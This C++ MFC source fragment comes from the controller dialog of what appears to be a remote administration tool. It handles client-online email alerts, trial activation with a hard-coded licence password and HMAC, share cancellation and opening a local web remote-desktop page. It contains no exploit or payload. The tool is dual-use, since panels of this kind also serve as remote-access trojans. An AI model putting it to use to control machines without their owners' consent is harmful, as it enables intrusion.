    EnterCriticalSection(&m_cs);
    POSITION Pos = m_CList_Online.GetFirstSelectedItemPosition();
    while (Pos) {
        int iItem = m_CList_Online.GetNextSelectedItem(Pos);
        context* ctx = GetContextByListIndex(iItem);
        if (!ctx) continue;

        // Prefer remark, fallback to computer name
        CString remark = m_ClientMap->GetClientMapData(ctx->GetClientID(), MAP_NOTE);
        CString hostName;
        if (!remark.IsEmpty()) {
            hostName = remark;
        } else {
            hostName = ctx->GetClientData(ONLINELIST_COMPUTER_NAME);
        }

        if (!hostName.IsEmpty()) {
            // Convert to UTF-8
            std::string nameUtf8 = CT2A(hostName, CP_UTF8);
            hostsToAdd.push_back(nameUtf8);
        }
    }
    LeaveCriticalSection(&m_cs);

    if (hostsToAdd.empty()) {
        return;
    }

    // Get current config and add new keywords
    NotifyConfig config = GetNotifyManager().GetConfig();
    NotifyRule& rule = config.GetRule();

    // Parse existing keywords into a set for deduplication (case-insensitive)
    std::set<std::string> existingKeywordsLower;  // lowercase for comparison
    std::vector<std::string> existingKeywords;     // original case for output
    std::string pattern = rule.matchPattern;
    size_t pos = 0;
    while ((pos = pattern.find(';')) != std::string::npos) {
        std::string kw = pattern.substr(0, pos);
        // Trim whitespace
        size_t start = kw.find_first_not_of(" \t");
        size_t end = kw.find_last_not_of(" \t");
        if (start != std::string::npos) {
            std::string trimmed = kw.substr(start, end - start + 1);
            existingKeywordsLower.insert(ToLowerCase(trimmed));
            existingKeywords.push_back(trimmed);
        }
        pattern.erase(0, pos + 1);
    }
    // Last keyword (or only keyword if no semicolon)
    if (!pattern.empty()) {
        size_t start = pattern.find_first_not_of(" \t");
        size_t end = pattern.find_last_not_of(" \t");
        if (start != std::string::npos) {
            std::string trimmed = pattern.substr(start, end - start + 1);
            existingKeywordsLower.insert(ToLowerCase(trimmed));
            existingKeywords.push_back(trimmed);
        }
    }

    // Add new hosts if not already present (case-insensitive check)
    int addedCount = 0;
    for (const auto& host : hostsToAdd) {
        if (existingKeywordsLower.find(ToLowerCase(host)) == existingKeywordsLower.end()) {
            existingKeywordsLower.insert(ToLowerCase(host));
            existingKeywords.push_back(host);
            addedCount++;
        }
    }

    if (addedCount == 0) {
        MessageBoxL("所有选中的主机已在上线提醒列表中", "提示", MB_ICONINFORMATION);
        return;
    }

    // Rebuild match pattern
    std::string newPattern;
    for (const auto& kw : existingKeywords) {
        if (!newPattern.empty()) {
            newPattern += ";";
        }
        newPattern += kw;
    }

    // Update config
    rule.matchPattern = newPattern;
    rule.enabled = true;
    rule.triggerType = NOTIFY_TRIGGER_HOST_ONLINE;
    rule.columnIndex = ONLINELIST_COMPUTER_NAME;

    GetNotifyManager().SetConfig(config);
    GetNotifyManager().SaveConfig();

    // Build message with SMTP warning if not configured
    CString msg;
    msg.Format(_TR("已添加 %d 个主机到上线提醒列表"), addedCount);
    if (!config.smtp.IsValid()) {
        msg += _T("\n\n");
        msg += _TR("注意: SMTP 未配置，请先在通知设置中配置邮箱");
    }
    MessageBoxL(msg, _TR("上线提醒"), MB_ICONINFORMATION);
}

void CMy2015RemoteDlg::OnMasterTrail()
{
    std::string pwd = THIS_CFG.GetStr("settings", "Password");
    BOOL noPwd = pwd.empty();
    if (!noPwd) {
		MessageBoxL("已有授权密码。请勿将本程序用于任何非法、违规的用途，否则后果自负！",
            "声明", MB_ICONINFORMATION);
        return;
    }
    if (IDYES != MessageBoxL("本软件仅限于合法、正当、合规的用途。\r\n您是否同意？",
        "声明", MB_ICONQUESTION | MB_YESNO))
        return;
    std::string master = THIS_CFG.GetStr("settings", "master");
    int bindType = THIS_CFG.GetInt("settings", "BindType");
    if (master != "127.0.0.1" || bindType != 1) {
        THIS_CFG.SetStr("settings", "master", "127.0.0.1");
        THIS_CFG.SetStr("settings", "BindType", "1");
    }

    THIS_CFG.SetStr("settings", "Password", "20260201-20280201-0020-be94-120d-20f9-919a");
    THIS_CFG.SetStr("settings", "PwdHmac", "6015188620429852704");
    THIS_CFG.SetStr("settings", "SN", getDeviceID("127.0.0.1"));
    MessageBoxL("设置成功，仅限本地使用！试用版本会与授权服务联网验证！\n如需离线使用，需要正式授权。",
        "警告", MB_ICONINFORMATION);
}

void CMy2015RemoteDlg::OnCancelShare()
{
    if(IDYES != MessageBoxL("确定取消分享主机? 将撤销全部的分享链接。", "提示", MB_YESNO | MB_ICONQUESTION))
        return;

    BYTE bToken[100] = { COMMAND_SHARE_CANCEL };
    SendSelectedCommand(bToken, sizeof(bToken));
}

void CMy2015RemoteDlg::OnWebRemoteControl()
{
    int port = THIS_CFG.GetInt("settings", "WebSvrPort", -1);
    if (port <= 0) {
        MessageBoxL("请在菜单设置Web端口!", "提示", MB_ICONINFORMATION);
    }
    else if (m_superPass.empty()) {
        MessageBoxL("请设置环境变量 " BRAND_ENV_VAR " 来使用Web远程桌面!", "提示", MB_ICONINFORMATION);
    }else {
        CString content;
        content.Format("http://127.0.0.1:%d", port);
        ShellExecute(NULL, _T("open"), content, NULL, NULL, SW_SHOWNORMAL);
        MessageBoxL("如需Web远程桌面跨网使用方案，请联系管理员!", "提示", MB_ICONINFORMATION);
    }
}
